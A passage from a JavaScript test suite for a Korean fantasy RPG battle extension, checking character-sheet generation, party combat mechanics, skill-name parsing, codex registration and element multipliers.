    matchLore: async () => ({ text: '### 마력 등급\n인치오 < 프로기오 < 도미누스' }), mentions: () => '',
    auxJson: async msgs => {
      const u = msgs[1].content; calls.push(u);
      if (/"brief"/.test(u)) return { name: '마탑 세계', stats: ['STR', 'INT', 'AGI', 'END', 'SEN', 'LUK'], elements: ['화염', '빙결'],
        chart: { 화염: { 빙결: 2 }, 빙결: { 화염: 0.5 } },
        tiers: [{ name: '인치오', hp: [150, 300], sp: [20, 50], stat: [15, 28] }, { name: '프로기오', hp: [400, 800], sp: [60, 150], stat: [35, 65] }, { name: '도미누스', hp: [900, 1600], sp: [180, 400], stat: [70, 130] }],
        brief: { combat: '마법 중심', ranks: '마력 5등급', elements: '화염은 빙결에 강함', player: '한결은 프로기오', storyteller: ['등급 이름을 그대로 쓴다', '주문엔 영창이 필요'] } };
      return { name: '한결', tierReason: '"프로기오" → 프로기오', tier: '프로기오', hp: 600, sp: 100, stats: { STR: 40, INT: 60, AGI: 40, END: 40, SEN: 40, LUK: 30 }, elements: ['화염'], skills: [{ name: '화염구', kind: 'magic', power: 70, cost: 20, element: '화염' }] };
    } };
  const s = G.stateOf({});
  await G.setupChat(s, fake);
  assert.equal(s.profile.tiers[1].name, '프로기오');
  assert.ok(Object.keys(s.profile.chart).length, 'world chart kept');
  assert.equal(s.brief.parts.ranks, '마력 5등급');
  assert.equal(s.brief.parts.storyteller.split('\n').length, 2);
  assert.ok(s.activated && s.player && s.player.tier === '프로기오');
  assert.ok(s.player.elements.length, 'player got a type');
  const sheetPrompt = calls[1];
  assert.ok(sheetPrompt.indexOf('PRIMARY SOURCE') < sheetPrompt.indexOf('Fairness'), 'persona comes first');
  assert.match(sheetPrompt, /마력 등급/); assert.match(sheetPrompt, /World brief/); assert.match(sheetPrompt, /"elements" is REQUIRED/);
});

/* 30 */ await test('요약 사용: 상시 주입은 짧은 메모만, 입력 줄이기는 페르소나를 건드리지 않는다', async () => {
  const Pr = await import(here + 'prompts.js');
  const A = await import(here + 'assist.js').catch(() => null);
  const t = Pr.worldPrompt({ mode: 'hybrid', profile: PROFILE, brief: '등급 이름을 그대로 쓴다' });
  assert.match(t, /World combat notes/); assert.match(t, /등급 이름을/);
  assert.ok(t.length < 2600, `world prompt too long: ${t.length}`);
  if (A) {
    const persona = '페르소나 설명 '.repeat(300);
    const msgs = Pr.sheetMessages({ profile: PROFILE, persona, personaName: '한결', lore: '로어 '.repeat(6000), scene: '대화 '.repeat(3000) });
    const fit = A.fitInput(msgs, { auxMaxInput: 6000 });
    assert.ok(fit.cut.length, 'something was cut');
    assert.ok(fit.messages[1].content.includes(persona.trim()), 'persona kept whole');
  }
});

/* 31 */ await test('파티전: 콜론·대괄호 스킬명·동료가 있어도 유저 기술이 누락되지 않는다', async () => {
  const s = G.stateOf({});
  s.profile = PROFILE;
  s.player = { ...C.normalizeSheet({ name: '한결', isPlayer: true, tier: 'C', hp: 600, sp: 120, stats: { STR: 60, INT: 30, AGI: 30, END: 50, SEN: 45, LUK: 30 },
    skills: [{ name: '화염: 섬광참', kind: 'physical', power: 70, cost: 15 }, { name: '[고유] 뇌격', kind: 'magic', power: 75, cost: 15 }] }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  G.beginBattle(s, { mode: 'party', title: 't',
    allies: [{ name: '화염 정령', hp: 500, sp: 100, stats: { STR: 30, INT: 50, AGI: 70, END: 40, SEN: 40, LUK: 20 }, skills: ['불씨: 마법 45'] }],
    enemies: [{ name: '고속 고블린', hp: 3000, sp: 100, stats: { STR: 20, INT: 10, AGI: 90, END: 40, SEN: 30, LUK: 10 }, skills: ['할퀴기: 물리 35'] }] },
    { originIndex: 0, originHash: '', settings: SET });
  // Direct command (panel mode) with bracketed skill name
  const r1 = await G.playLocal(s, '⚔[[고유] 뇌격 → 고속 고블린]', deps, { commands: [{ actor: 'player', type: 'skill', skill: '[고유] 뇌격', target: '고속 고블린' }] });
  assert.ok(r1?.entry?.events.some(e => e.t === 'use' && e.who === '한결' && e.skill === '[고유] 뇌격'), 'bracket skill did not fire');
  assert.ok(r1.entry.events.some(e => e.t === 'use' && e.who === '고속 고블린'), 'fast enemy should also act');
  // Text quick parse (chat mode) with colon skill matching ally prefix ("화염: 섬광참" vs ally "화염 정령")
  const r2 = await G.playLocal(s, '⚔[화염: 섬광참 → 고속 고블린]', deps);
  assert.ok(r2?.entry?.events.some(e => e.t === 'use' && e.who === '한결' && e.skill === '화염: 섬광참'), 'colon skill hijacked or skipped');
});

/* 32 */ await test('파티전: 유저 충전이 끊기면 비틀거림 후 다음 턴에 정상 회복된다', () => {
  const me = { ...C.normalizeSheet({ name: '한결', isPlayer: true, tier: 'C', hp: 3000, sp: 200, stats: { STR: 60, INT: 60, AGI: 20, END: 50, SEN: 40, LUK: 20 },
    skills: [{ name: '메테오', kind: 'magic', power: 140, cost: 40, charge: true }, { name: '섬광 베기', kind: 'physical', power: 60, cost: 10 }] }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  const foe = C.normalizeSheet({ name: '고속 기사', tier: 'C', hp: 5000, sp: 100, stats: { STR: 60, INT: 20, AGI: 95, END: 40, SEN: 80, LUK: 30 },
    skills: [{ name: '강타', kind: 'physical', power: 60, cost: 0 }] }, PROFILE, { side: 'enemy' });
  let b = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: 'brk' });
  // Turn 1: player starts charging
  let r = E.resolveTurn(b, [{ actor: 'player', type: 'skill', skill: '메테오', target: '고속 기사' }]);
  assert.ok(r.battle.fighters.find(f => f.isPlayer).charging, 'player should be charging');
  // Turn 2: faster enemy breaks the charge before player releases
  r.battle.fighters.find(f => f.isPlayer).charging.threshold = 1;
  r = E.resolveTurn(r.battle, [{ actor: 'player', type: 'release', skill: '메테오' }]);
  assert.ok(r.events.some(e => e.t === 'break' && e.who === '한결'), 'charge should be broken');
  assert.ok(!r.events.some(e => e.t === 'use' && e.who === '한결' && e.skill === '메테오'), 'broken charge must not release');
  assert.ok(r.events.some(e => e.t === 'staggered' && e.who === '한결'), 'player should stagger this turn');
  assert.equal(r.battle.fighters.find(f => f.isPlayer).staggered, false, 'stagger must clear after taking effect');
  // Turn 3: player acts normally again
  r = E.resolveTurn(r.battle, [{ actor: 'player', type: 'skill', skill: '섬광 베기', target: '고속 기사' }]);
  assert.ok(r.events.some(e => e.t === 'use' && e.who === '한결' && e.skill === '섬광 베기'), 'player must be able to use skills next turn');
});

/* 33 */ await test('서술: blocked 이벤트가 전투 후열 차단과 잠입 불가(why)를 모두 정확히 출력한다', async () => {
  const N = await import(here + 'narrate.js');
  assert.match(N.eventLine({ t: 'blocked', who: '철수', target: '궁수' }), /후열.*궁수|궁수.*후열/);
  assert.match(N.eventLine({ t: 'blocked', who: '철수', why: 'sp' }), /숨이 차서/);
  assert.match(N.eventLine({ t: 'blocked', who: '철수', why: 'stones' }), /돌이 없다/);
  assert.match(N.pkLines([{ t: 'blocked', who: '철수', target: '궁수' }])[0], /궁수/);
  assert.match(N.pkLines([{ t: 'blocked', who: '철수', why: 'sp' }])[0], /숨이 차서/);
});

/* 34 */ await test('엔진: 다중 행동(actions:2) 전투원의 staggered는 1회만 발동하고 두 번째 행동은 정상 진행한다', () => {
  const me = { ...C.normalizeSheet({ name: '한결', isPlayer: true, tier: 'C', hp: 3000, sp: 100, stats: { STR: 40, AGI: 20, END: 50, INT: 30, SEN: 30, LUK: 20 } }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  const boss = C.normalizeSheet({ name: '쌍두룡', tier: 'C', threat: 'boss', actions: 2, hp: 5000, sp: 100, stats: { STR: 40, AGI: 50, END: 40, INT: 40, SEN: 40, LUK: 20 }, skills: [{ name: '물어뜯기', kind: 'physical', power: 50, cost: 0 }] }, PROFILE, { side: 'enemy' });
  const b = E.createBattle({ party: [me], enemies: [boss], profile: PROFILE, seed: 'multi-stag' });
  b.fighters.find(f => f.name === '쌍두룡').staggered = true;
  const r = E.resolveTurn(b, [{ actor: 'player', type: 'defend' }]);
  const bossEv = r.events.filter(e => e.who === '쌍두룡');
  assert.equal(bossEv.filter(e => e.t === 'staggered').length, 1, `expected 1 stagger, got ${JSON.stringify(bossEv.map(e => e.t))}`);
  assert.equal(bossEv[0].t, 'staggered', 'stagger should occur on slot 0 before slot 1 acts');
  assert.ok(bossEv.some(e => e.t === 'use'), 'second action slot should still act');
});

/* 35 */ await test('채팅 퀵 파싱: 중첩 대괄호 스킬명과 1:1 대결 콜론 스킬명을 깨지지 않게 파싱한다', async () => {
  const Sh = await import(here + 'modes/shared.js');
  const Duel = (await import(here + 'modes/duel.js')).default;
  const blocks = Sh.quickBlocks('⚔[[고유] 뇌격 → 고속 고블린 #ab12] ⚔[화염: 섬광참 → 늑대]');
  assert.equal(blocks.length, 2);
  assert.equal(blocks[0].body, '[고유] 뇌격 → 고속 고블린');
  assert.equal(blocks[0].nonce, 'ab12');
  assert.equal(blocks[1].body, '화염: 섬광참 → 늑대');
  const stDuel = Duel.create({
    spec: { flee: true }, profile: PROFILE, seed: 'duel-q', settings: SET,
    party: [{ id: 'player', isPlayer: true, name: '한결', hp: 500, sp: 100, skills: [{ name: '제1장: 일격', kind: 'physical', power: 60, cost: 10 }, { name: '제2장: 일격', kind: 'magic', power: 70, cost: 10 }] }],
    enemies: [{ name: '라이벌', hp: 500, sp: 100 }],
  });
  assert.equal(Duel.quick('제2장: 일격 → 라이벌', stDuel)?.skill, '제2장: 일격');
  assert.equal(Duel.quick('한결: 제1장: 일격 → 라이벌', stDuel)?.skill, '제1장: 일격');
});

/* 36 */ await test('페르소나 조회: ST의 persona_descriptions / chatMetadata / extensionPrompts를 폴백으로 정확히 읽는다', async () => {
  const A = await import(here + 'assist.js');
  // 1) legacy persona_description is empty, but chatMetadata.persona points to persona_descriptions entry
  const r1 = A.resolvePersona({
    name1: '아르테',
    chatMetadata: { persona: 'arte.png' },
    powerUserSettings: {
      persona_description: '',
      personas: { 'arte.png': '아르테', 'other.png': '초보' },
      persona_descriptions: {
        'arte.png': { description: 'S급 대마법사. 8서클 화염 마법을 구사한다.' },
        'other.png': { description: '하급 모험가' },
      },
    },
  }, null);
  assert.match(r1.text, /S급 대마법사/);
  assert.equal(r1.source, 'chatMetadata:arte.png');

  // 2) no chatMetadata lock, matched via name1 in personas
  const r2 = A.resolvePersona({
    name1: '아르테',
    powerUserSettings: {
      persona_description: '하급 모험가 (오래된 값)',
      personas: { 'arte.png': '아르테' },
      persona_descriptions: { 'arte.png': { description: '최상급 검사' } },
    },
  }, null);
  assert.equal(r2.text, '최상급 검사');
  assert.equal(r2.source, 'name1:arte.png');

  // 3) extensionPrompts['1_persona'] fallback
  const r3 = A.resolvePersona({
    name1: '유저',
    powerUserSettings: { persona_description: '' },
    extensionPrompts: { '1_persona': { value: 'A랭크 암살자' } },
  }, null);
  assert.equal(r3.text, 'A랭크 암살자');
  assert.equal(r3.source, 'extensionPrompts');
});

/* 37 */ await test('등급 매칭: tierOf가 긴 이름(최상급/SS)을 짧은 이름(상급/S)보다 우선 매칭한다', () => {
  const prof = C.normalizeProfile({
    name: '테스트',
    tiers: [
      { name: '하급', aliases: ['1서클'], stat: 20, hp: 200, sp: 100 },
      { name: '상급', aliases: ['5서클'], stat: 60, hp: 600, sp: 300 },
      { name: '최상급', aliases: ['8서클'], stat: 120, hp: 1200, sp: 600 },
    ],
  });
  assert.equal(C.tierOf(prof, '최상급 마법사')?.name, '최상급');
  assert.equal(C.tierOf(prof, '상급 기사')?.name, '상급');
  assert.equal(C.tierOf(prof, '8서클 대마법사')?.name, '최상급');
});

/* 38 */ await test('배틀 생성 2단계: 1단계는 로어북 미조회, 도감/잡병은 즉시 생성, 미등록 주요 인물만 로어 조회 후 도감 등록한다', async () => {
  const s = G.stateOf({});
  s.profile = PROFILE;
  s.player = { ...C.normalizeSheet({ name: '한결', isPlayer: true, tier: 'C', hp: 500, sp: 200, stats: { STR: 40, AGI: 40, END: 40, INT: 40, SEN: 40, LUK: 30 } }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  const store = new Map();
  const codex = { list: () => [...store.values()], put: e => store.set(e.id, e) };
  // Pre-register companion '세라' in codex
  G.registerCharacter(s, { codex }, { name: '세라', tier: 'C', hp: 450, sp: 220, skills: [{ name: '치유의 빛', kind: 'heal', power: 70, cost: 20, target: 'ally' }] }, { side: 'ally' });

  const loreQueries = [];
  let auxCalls = 0;
  const deps = {
    settings: () => ({ ...SET, autoRegister: true, forgeLore: 'auto' }),
    auxReady: () => true,
    persona: () => ({ name: '한결', text: 'C급 검사' }),
    scene: () => '흑기사 발렌틴이 고블린 둘을 이끌고 나타났고, 세라가 옆에 섰다.',
    lore: async () => { throw new Error('forgeSpec must not dump full lorebook'); },
    matchLore: async q => {
      loreQueries.push(q);
      return { text: '발렌틴은 B급 암흑 기사단장이다. 흑염참을 사용한다.', names: ['발렌틴'], important: true };
    },
    mentions: () => '발렌틴이 검은 검을 뽑았다.',
    character: () => '',
    rosterBrief: () => '',
    codex,
    auxJson: async (msgs) => {
      auxCalls++;
      if (auxCalls === 1) {
        // Step 1 must NOT have called matchLore yet
        assert.equal(loreQueries.length, 0, 'Step 1 planner must not call matchLore before classifying');
        return {
          mode: 'party', title: '흑기사의 습격', place: '성문 앞', flee: true,
          enemies: [
            { kind: 'major', name: '발렌틴', aliases: ['흑기사'], threat: 'boss', row: 'front', concept: '암흑 기사단장' },
            { kind: 'mook', name: '고블린 병사', count: 2, threat: 'minion', tier: 'E', row: 'front', skills: [{ name: '창 찌르기', kind: 'physical', power: 55, cost: 10 }] },
          ],
          allies: [
            { kind: 'codex', ref: '세라', row: 'back' },
          ],
        };
      }
      // Step 2: only called for unregistered major character '발렌틴'
      const userMsg = msgs.find(m => m.role === 'user')?.content ?? '';
      assert.match(userMsg, /발렌틴/);
      assert.match(userMsg, /흑염참/);
      return {
        name: '발렌틴', tier: 'B', threat: 'boss', hp: 1400, sp: 400,
        stats: { STR: 70, AGI: 55, END: 65, INT: 50, SEN: 50, LUK: 30 },
        skills: [{ name: '흑염참', kind: 'physical', power: 110, cost: 30, element: 'dark' }],
      };
    },
  };

  const spec = await G.forgeSpec(s, deps, { hint: '' });
  assert.equal(auxCalls, 2, '1 planner call + 1 sheet call for unregistered major only');
  assert.equal(loreQueries.length, 1, 'matchLore should be called ONLY once for 발렌틴');
  assert.match(loreQueries[0], /발렌틴/);
  assert.equal(spec.enemies.length, 3, '1 major boss + 2 cloned mooks');
  assert.equal(spec.enemies[0].name, '발렌틴');
  assert.ok(spec.enemies[0].codexId, 'major character must be registered into codex and linked');
  assert.equal(spec.enemies[1].name, '고블린 병사 A');
  assert.equal(spec.enemies[2].name, '고블린 병사 B');
  assert.ok(!spec.enemies[1].codexId, 'mooks must NOT be registered into codex');
  assert.equal(spec.allies.length, 1);
  assert.equal(spec.allies[0].name, '세라');
  assert.ok(spec.allies[0].codexId, 'codex ally reused directly');
  assert.ok(G.codexFind({ codex }, '발렌틴'), '발렌틴 should now exist in codex for future battles');
});

/* 39 */ await test('고유 대사 + pkLines: 캐릭터 lines 보존, 큰 기술/KO 대사 및 dot/consume/finisher가 출력된다', async () => {
  const N = await import(here + 'narrate.js');
  const hero = { ...C.normalizeSheet({ name: '아르테', isPlayer: true, tier: 'C', hp: 1000, sp: 200, stats: { STR: 50, AGI: 50, END: 40, INT: 50, SEN: 40, LUK: 20 }, skills: [{ name: '유성 베기', kind: 'physical', power: 90, cost: 20 }], lines: { attack: '여기서 끝낸다!', ko: '아직… 안 돼…' } }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  const foe = C.normalizeSheet({ name: '기사', tier: 'F', hp: 10, sp: 100, stats: { STR: 10, AGI: 10, END: 10, INT: 10, SEN: 10, LUK: 10 }, lines: { ko: '크윽… 분하다!' } }, PROFILE, { side: 'enemy' });
  assert.equal(hero.lines?.attack, '여기서 끝낸다!');
  assert.equal(foe.lines?.ko, '크윽… 분하다!');
  const b = E.createBattle({ party: [hero], enemies: [foe], profile: PROFILE, seed: 'lines-test' });
  const r = E.resolveTurn(b, [{ actor: 'player', type: 'skill', skill: '유성 베기', target: '기사' }]);
  const useEv = r.events.find(e => e.t === 'use' && e.who === '아르테');
  const downEv = r.events.find(e => e.t === 'down' && e.who === '기사');
  assert.equal(useEv?.line, '여기서 끝낸다!');
  assert.equal(downEv?.line, '크윽… 분하다!');
  const lines = N.pkLines([
    useEv,
    { t: 'dot', who: '기사', status: 'burn', dmg: 30 },
    { t: 'consume', who: '기사', status: 'mark' },
    { t: 'finisher', who: '아르테', target: '기사', line: '마무리다!' },
    downEv,
  ]);
  assert.ok(lines.some(l => l.includes('여기서 끝낸다!')), 'attack line shown');
  assert.ok(lines.some(l => l.includes('30의 피해')), 'dot line shown');
  assert.ok(lines.some(l => l.includes('표식') && l.includes('터졌다')), 'consume line shown');
  assert.ok(lines.some(l => l.includes('마무리다!')), 'finisher quote shown');
  assert.ok(lines.some(l => l.includes('끝장냈다')), 'finisher line shown');
  assert.ok(lines.some(l => l.includes('크윽… 분하다!')), 'ko line shown');
});

/* 40 */ await test('결과 정비: claimLoot(중복 방지/수량)와 restAfterBattle(단기/완전 회복)이 정상 반영된다', () => {
  const s = G.stateOf({});
  s.player = { id: 'player', isPlayer: true, name: '한결', hp: 100, maxHp: 500, sp: 20, maxSp: 200, statuses: [{ id: 'burn', turns: 2 }] };
  s.companions = [{ id: 'c1', codexId: 'cx1', name: '세라', hp: 0, maxHp: 400, sp: 50, maxSp: 200, statuses: [] }];
  s.roster = { cx1: { hp: 0, maxHp: 400, sp: 50, maxSp: 200, statuses: [] } };
  const b = { loot: ['하급 포션 ×2', '마석'], lootClaimed: false };
  const a1 = G.claimLoot(s, b);
  assert.equal(a1.length, 2);
  assert.equal(s.inventory.find(i => i.name === '하급 포션')?.count, 2);
  assert.equal(G.claimLoot(s, b).length, 0, 'second claim must be no-op');
  G.restAfterBattle(s, 'short');
  assert.equal(s.player.hp, 250);
  assert.ok(s.companions[0].hp > 0 && s.roster.cx1.hp === s.companions[0].hp);
  G.restAfterBattle(s, 'full');
  assert.equal(s.player.hp, 500);
  assert.equal(s.player.sp, 200);
  assert.equal(s.player.statuses.length, 0);
});

/* 41 */ await test('배틀 생성 병렬화: 미등록 주요 인물 4명이 동시성 상한(2) 내에서 처리되고 1명 실패해도 나머지가 유지된다', async () => {
  const s = G.stateOf({});
  s.profile = PROFILE;
  s.player = { ...C.normalizeSheet({ name: '한결', isPlayer: true, tier: 'C', hp: 500, sp: 200 }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  const store = new Map();
  const codex = { list: () => [...store.values()], put: e => store.set(e.id, e) };
  let active = 0, peak = 0, calls = 0;
  const deps = {
    settings: () => ({ ...SET, autoRegister: true, forgeLore: 'auto' }),
    auxReady: () => true,
    persona: () => ({ name: '한결', text: 'C급 검사' }),
    scene: () => '사천왕 카인, 아벨, 루나, 드레이크가 나타났다.',
    lore: async () => '',
    matchLore: async () => ({ text: '', names: [] }),
    codex,
    auxJson: async (msgs) => {
      calls++;
      if (calls === 1) {
        return {
          mode: 'party', title: '사천왕 습격', place: '성채', flee: true,
          enemies: [
            { kind: 'major', name: '카인', threat: 'elite', concept: '단검' },
            { kind: 'major', name: '아벨', threat: 'elite', concept: '독침' },
            { kind: 'major', name: '루나', threat: 'elite', concept: '빙결' },
            { kind: 'major', name: '드레이크', threat: 'boss', concept: '화염' },
          ],
          allies: [],
        };
      }
      active++; peak = Math.max(peak, active);
      await new Promise(r => setTimeout(r, 15));
      active--;
      const txt = msgs.find(m => m.role === 'user')?.content ?? '';
      const name = ['카인', '아벨', '루나', '드레이크'].find(n => txt.includes(`"${n}"`)) ?? '카인';
      if (name === '아벨') throw new Error('429 rate limit');
      return { name, tier: 'C', hp: 600, sp: 200, skills: [{ name: `${name}의 일격`, kind: 'physical', power: 80, cost: 20 }] };
    },
  };
  const spec = await G.forgeSpec(s, deps);
  assert.equal(peak, 2, `concurrency limit should cap active calls at 2, got ${peak}`);
  assert.deepEqual(spec.enemies.map(e => e.name), ['카인', '아벨', '루나', '드레이크']);
  assert.equal(spec.enemies[0]._src, 'major');
  assert.equal(spec.enemies[1]._src, 'mook', 'failed major falls back cleanly without aborting others');
  assert.ok(G.codexFind({ codex }, '카인') && G.codexFind({ codex }, '루나') && G.codexFind({ codex }, '드레이크'));
});

/* 42 */ await test('스토리 중 도감 성장: stateMessages+parseChange+applyChanges가 미잠금 도감 인물을 갱신하고 잠금 인물은 보호한다', async () => {
  const Pr = await import(here + 'prompts.js');
  const s = G.stateOf({});
  s.profile = PROFILE;
  s.player = { ...C.normalizeSheet({ name: '한결', isPlayer: true, tier: 'C', hp: 500, sp: 200 }, PROFILE, { side: 'ally' }), id: 'player', isPlayer: true };
  const store = new Map();
  const codex = { list: () => [...store.values()], put: e => store.set(e.id, e) };
  const sera = G.registerCharacter(s, { codex }, { name: '세라', tier: 'D', hp: 350, sp: 180, skills: [{ name: '치유', kind: 'heal', power: 60, cost: 15 }] }, { side: 'ally' });
  const boss = G.registerCharacter(s, { codex }, { name: '발렌틴', tier: 'B', hp: 1200, sp: 300 }, { side: 'enemy', locked: true });
  const msgs = Pr.stateMessages({ status: '한결 [C]: HP 500/500', inventory: '', text: '세라가 성광의 방패를 깨우쳤다.', codex: '- 세라 [D]\n- 발렌틴 [B] (locked)', profile: PROFILE });
  assert.match(msgs[1].content, /Registered codex characters/);
  assert.match(msgs[1].content, /npc:/);
  const ops = P.parseChange('npc: 세라 | tier C | learn 성광의 방패: guard 0 light (아군 보호)\nnpc: 발렌틴 | tier S');
  G.applyChanges(s, ops, { codex });
  const seraSheet = G.rosterSheet(s, store.get(sera.id));
  const bossSheet = G.rosterSheet(s, store.get(boss.id));
  assert.equal(seraSheet.tier, 'C');
  assert.ok(seraSheet.skills.some(k => k.name === '성광의 방패'), '세라 should learn new skill');
  assert.equal(bossSheet.tier, 'B', 'locked codex character must not be overwritten');
});

/* 43 */ await test('스킬 개수: 기본 2~6개 상한(포켓몬 룰도 6개)이고 명시적 요청 시 상한이 확장된다', () => {
  const pokeProf = C.setTypeSystem(PROFILE, 'pokemon');
  const mkSkills = n => Array.from({ length: n }, (_, i) => ({ name: `기술${i + 1}`, kind: 'physical', power: 55, cost: 15 }));
  const sh1 = C.normalizeSheet({ name: '유나', tier: 'C', hp: 500, sp: 200, skills: mkSkills(6) }, pokeProf, { side: 'ally' });
  C.auditSheet(sh1, pokeProf);
  assert.equal(sh1.skills.length, 6, 'Pokémon mode should allow up to 6 skills by default');
  assert.equal(C.requestedSkillCap('평범한 검사'), 6);
  assert.equal(C.requestedSkillCap('스킬 8개로 만들어줘'), 8);
  assert.equal(C.requestedSkillCap('스킬 하나 더 추가해줘', { current: sh1 }), 8);
  const sh2 = C.normalizeSheet({ name: '아르카', tier: 'B', hp: 700, sp: 250, skills: mkSkills(8) }, PROFILE, { side: 'ally' });
  C.auditSheet(sh2, PROFILE, { maxSkills: C.requestedSkillCap('스킬 8개') });
  assert.equal(sh2.skills.length, 8, 'explicitly requested 8 skills should not be truncated');
});

/* 44 */ await test('상성 배율 압축: 세계관·포켓몬 모두 2배→1.5배, 4배→2배, 0.5배→0.75배, 0.25배→0.5배, 무효→0배로 적용된다', () => {
  const worldProf = C.normalizeProfile({ elements: ['불', '물', '얼음', '바람', '대지', '전기'], chart: { fire: { ice: 2, wind: 2, water: 0.5, earth: 0.5 }, electric: { earth: 0 } } });
  const pokeProf = C.setTypeSystem(worldProf, 'pokemon');
  const make = (name, elements, ptypes, prof) => C.normalizeSheet({ name, tier: 'C', hp: 500, sp: 200, stats: { STR: 30, INT: 30, END: 30, WIL: 30, AGI: 30, LUK: 20 }, elements, ptypes }, prof, { side: 'enemy' });
  const bw = E.createBattle({ party: [make('아군', ['불'], ['불꽃'], worldProf)], enemies: [make('단일약점', ['얼음'], ['얼음'], worldProf), make('이중약점', ['얼음', '바람'], ['얼음', '풀'], worldProf), make('단일반감', ['물'], ['물'], worldProf), make('이중반감', ['물', '대지'], ['물', '바위'], worldProf), make('무효', ['대지'], ['땅'], worldProf)], profile: worldProf, seed: 'mul-w' });
  assert.equal(E.elementMul(bw.fighters[1], 'fire', bw).mul, 1.5, 'world 2x → 1.5x');
  assert.equal(E.elementMul(bw.fighters[2], 'fire', bw).mul, 2, 'world 4x → 2x');
  assert.equal(E.elementMul(bw.fighters[3], 'fire', bw).mul, 0.75, 'world 0.5x → 0.75x');
  assert.equal(E.elementMul(bw.fighters[4], 'fire', bw).mul, 0.5, 'world 0.25x → 0.5x');
  assert.equal(E.elementMul(bw.fighters[5], 'electric', bw).mul, 0, 'world immune → 0');
  const bp = E.createBattle({ party: [make('아군', ['불'], ['불꽃'], pokeProf)], enemies: [make('풀', ['바람'], ['풀'], pokeProf), make('풀벌레', ['바람'], ['풀', '벌레'], pokeProf), make('물', ['물'], ['물'], pokeProf), make('물드래곤', ['물'], ['물', '드래곤'], pokeProf), make('땅', ['대지'], ['땅'], pokeProf)], profile: pokeProf, seed: 'mul-p' });
  assert.equal(E.elementMul(bp.fighters[1], 'fire', bp).mul, 1.5, 'pokemon 2x → 1.5x');
  assert.equal(E.elementMul(bp.fighters[2], 'fire', bp).mul, 2, 'pokemon 4x → 2x');
  assert.equal(E.elementMul(bp.fighters[3], 'fire', bp).mul, 0.75, 'pokemon 0.5x → 0.75x');
  assert.equal(E.elementMul(bp.fighters[4], 'fire', bp).mul, 0.5, 'pokemon 0.25x → 0.5x');
  assert.equal(E.elementMul(bp.fighters[5], 'electric', bp).mul, 0, 'pokemon immune → 0');
  assert.equal(bw.scale, bp.scale, 'world and pokemon share clean base scale');
});

/* 45 */ await test('세계관/포켓몬 속성 동시 생성 및 전환: world↔pokemon 왕복 전환해도 커스텀 세계관 상성표와 양쪽 속성이 유지된다', () => {
  const worldProf = C.normalizeProfile({
    elements: ['불', '성광', '심연'],
    pokeMap: { 성광: '페어리', 심연: '악' },
    chart: { 성광: { 심연: 2 }, 심연: { 성광: 0.5 } },
  });
  const switchedPoke = C.setTypeSystem(worldProf, 'pokemon');
  const switchedBack = C.setTypeSystem(switchedPoke, 'world');
  assert.equal(switchedBack.chart['성광']?.['심연'], 2, 'custom world chart must survive world→pokemon→world switch');
  assert.equal(switchedBack.chart['심연']?.['성광'], 0.5);
  const sh = C.normalizeSheet({ name: '세라핀', tier: 'B', hp: 600, sp: 200, ptypes: ['페어리'] }, switchedPoke, { side: 'ally' });
  assert.deepEqual(C.typesFor(sh, 'pokemon'), ['fairy']);
  assert.ok(C.typesFor(sh, 'world').length >= 1, 'world elements should be populated even when created from ptypes');
});

/* 46 */ await test('전투 스텝 재생 순서: 느린 캐릭터의 부가효과(상태이상·스탯변화·SP)가 자기 턴 전 스텝에 미리 뜨지 않는다', async () => {
  const UI = await import(here + 'ui.js');
  const start = {
    아리아: { hp: 500, maxHp: 500, sp: 100, maxSp: 100, down: false, statuses: [], stages: {}, row: 'front', charging: null, side: 'ally' },
    고블린: { hp: 400, maxHp: 400, sp: 80, maxSp: 80, down: false, statuses: [], stages: {}, row: 'front', charging: null, side: 'enemy' },
  };
  const events = [
    { t: 'turn', n: 1 },
    { t: 'use', who: '아리아', skill: '검격', cost: 20, kind: 'physical' },
    { t: 'hit', who: '아리아', target: '고블린', dmg: 120, hp: 280, maxHp: 400 },
    { t: 'use', who: '고블린', skill: '독침', cost: 15, kind: 'physical' },
    { t: 'hit', who: '고블린', target: '아리아', dmg: 60, hp: 440, maxHp: 500 },
    { t: 'status', who: '아리아', status: 'poison', turns: 3 },
    { t: 'stage', who: '아리아', stat: 'def', delta: -1 },
    { t: 'dot', who: '아리아', status: 'poison', dmg: 40 },
    { t: 'hit', who: '아리아', target: '아리아', dmg: 40, hp: 400, maxHp: 500, label: '중독' },
  ];
  const { steps } = UI.buildSteps(events, start, { showRolls: false });
  assert.equal(steps.length, 3, 'should split into step1(아리아), step2(고블린), step3(턴종료 도트)');
  // Step 1 (아리아의 턴): 고블린의 독침이 아직 발동 전이므로 아리아에게 중독·방어감소가 없어야 한다
  assert.deepEqual(steps[0].statuses['아리아'], [], 'step 1 must NOT show poison before 고블린 acts');
  assert.deepEqual(steps[0].stages['아리아'], {}, 'step 1 must NOT show def-1 before 고블린 acts');
  assert.equal(steps[0].sp['아리아'], 80);
  assert.equal(steps[0].sp['고블린'], 80, '고블린 SP must not decrease before its turn');
  assert.equal(steps[0].hp['아리아'], 500);
  assert.equal(steps[0].hp['고블린'], 280);
  // Step 2 (고블린의 턴): 이제 독·방어감소·피해가 적용된다 (아직 턴 종료 도트는 미적용)
  assert.equal(steps[1].statuses['아리아'].some(x => x.id === 'poison'), true);
  assert.equal(steps[1].stages['아리아'].def, -1);
  assert.equal(steps[1].hp['아리아'], 440);
  assert.equal(steps[1].sp['고블린'], 65);
  // Step 3 (턴 종료 도트): 중독 피해 40 적용
  assert.equal(steps[2].hp['아리아'], 400);
});

/* 47 */ await test('교체 시 휘발성 상태이상(표식·실명·보호막·스탯변화)은 해제되고 지속 상태이상(화상·중독·빙결)은 유지된다', () => {
  const f = {
    stages: { pow: 2, def: -1 },
    charging: { skill: '필살기' },
    guard: true,
    taunter: 'e1',
    statuses: [
      { id: 'burn', turns: 3 },
      { id: 'poison', turns: 4 },
      { id: 'mark', turns: 3 },
      { id: 'blind', turns: 2 },
      { id: 'shield', turns: 2 },
    ],
  };
  E.clearVolatileOnSwitch(f);
  assert.deepEqual(f.stages, {});
  assert.equal(f.charging, null);
  const ids = f.statuses.map(s => s.id);
  assert.ok(ids.includes('burn') && ids.includes('poison'), 'persistent ailments must remain on switch');
